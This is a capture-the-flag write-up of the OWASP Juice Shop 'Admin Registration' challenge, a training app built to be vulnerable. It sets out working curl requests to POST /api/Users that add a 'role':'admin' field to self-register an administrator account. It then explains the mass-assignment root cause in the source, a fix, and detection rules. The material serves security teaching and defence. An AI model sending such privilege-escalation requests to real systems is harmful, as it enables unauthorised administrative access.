# Admin Registration

| Category | Difficulty | OWASP Top 10 (2021) | CWE | CVSS 3.1 |
|---|---|---|---|---|
| Improper Input Validation | ⭐⭐⭐ | A01 Broken Access Control (privilege escalation) | [CWE-915](https://cwe.mitre.org/data/definitions/915.html), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) | 9.8 Critical · `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

> **TL;DR:** The registration form only exposes email + password, but `POST /api/Users` happily accepts a `role` field and binds it onto the new account. Adding `"role":"admin"` to the request body registers an **admin**. There *is* server-side validation on `role` — it just allows `admin` to be self-assigned.

> **Write-side mass assignment, same class as [Forged Feedback](../broken-access-control/forged-feedback.md)** — there the client forged `UserId`; here it forges `role`. Same bug, far bigger payoff: self-service admin.

## My approach

Same instinct as Forged Feedback: the account object has more fields than the form shows, and `role` is the one that matters. I built the request straight from `curl` against `POST /api/Users`.

First I fat-fingered the value to sanity-check whether the server validates it at all:

```bash
curl 'http://localhost:3000/api/Users' -H 'Content-Type: application/json' \
  --data-raw '{"email":"you@test.com","password":"Pass123!","passwordRepeat":"Pass123!","role":"addmin"}'
# -> {"message":"Validation error: Validation isIn on role failed", ...}
```

That rejection was the **tell**: the server *does* validate `role` against an allowlist — but if `addmin` is rejected, a *correct* role string would pass. So I sent the real one:

```bash
curl 'http://localhost:3000/api/Users' -H 'Content-Type: application/json' \
  --data-raw '{"email":"you@test.com","password":"Pass123!","passwordRepeat":"Pass123!","role":"admin"}'
# -> {"status":"success","data":{..."role":"admin","profileImage":".../defaultAdmin.png"...}}
```

Account created with `role: admin`. The response even swapped in the **admin default avatar**, confirming the server treated it as a genuine admin.

## Exploit

```bash
curl -X POST 'http://localhost:3000/api/Users' \
  -H 'Content-Type: application/json' \
  --data-raw '{"email":"attacker@evil.com","password":"Pass123!","passwordRepeat":"Pass123!","role":"admin"}'
```

Then log in with those credentials → full admin account, no approval, no existing privileges required.

## Root cause (confirmed in source)

This is the subtle part, and it's *why* Juice Shop files it under **Improper Input Validation**: validation exists, but it validates the **wrong property**.

[`models/user.ts#L76-L81`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/models/user.ts#L76)

```ts
role: {
  type: DataTypes.STRING,
  defaultValue: 'customer',
  validate: {
    isIn: [['customer', 'deluxe', 'accounting', 'admin']]   // 'admin' is an allowed value!
  },
  ...
}
```

Two failures combine:

1. **Mass assignment (CWE-915).** `POST /api/Users` is the auto-generated REST create endpoint; it binds `role` from the request body onto the model. The field should never be settable by an anonymous registrant — it should be forced to `customer`.
2. **The validation checks membership, not authorization (CWE-269).** `isIn` only asks *"is this a known role?"* — and `admin` is in the list, so it passes. That's why `addmin` (not a role) is rejected but `admin` (a real, privileged role) sails through. **Validating that a value is well-formed is not the same as authorizing who may set it.**

## Fix

```ts
// Registration must force the role server-side; never trust the body.
const user = await UserModel.create({
  email: req.body.email,
  password: req.body.password,
  role: 'customer'          // hard-coded; ignore any client-supplied role
})
```

Principles:
- **Allowlist writable fields.** For public registration, only `email` and `password` are bindable. `role`, `id`, `isActive`, `deluxeToken` must be server-controlled.
- **Separate "valid" from "permitted."** `isIn` guarantees a value is *recognised*; a separate authorization check must decide whether *this actor* may assign it. Privileged roles are assignable only by an existing admin, through a protected endpoint.
- **Least privilege by default.** New accounts default to the lowest role; elevation is an explicit, audited action.

## Detection

- A `POST /api/Users` whose body contains `role` (especially `admin`/`accounting`) is never legitimate self-registration — log and alert on it.
- Audit for accounts whose `role` is privileged but whose creation wasn't performed by an existing admin.
- Same mass-assignment review as [Forged Feedback](../broken-access-control/forged-feedback.md) and the read-side [Password Hash Leak](../sensitive-data-exposure/password-hash-leak.md) — every endpoint, every client-settable field.
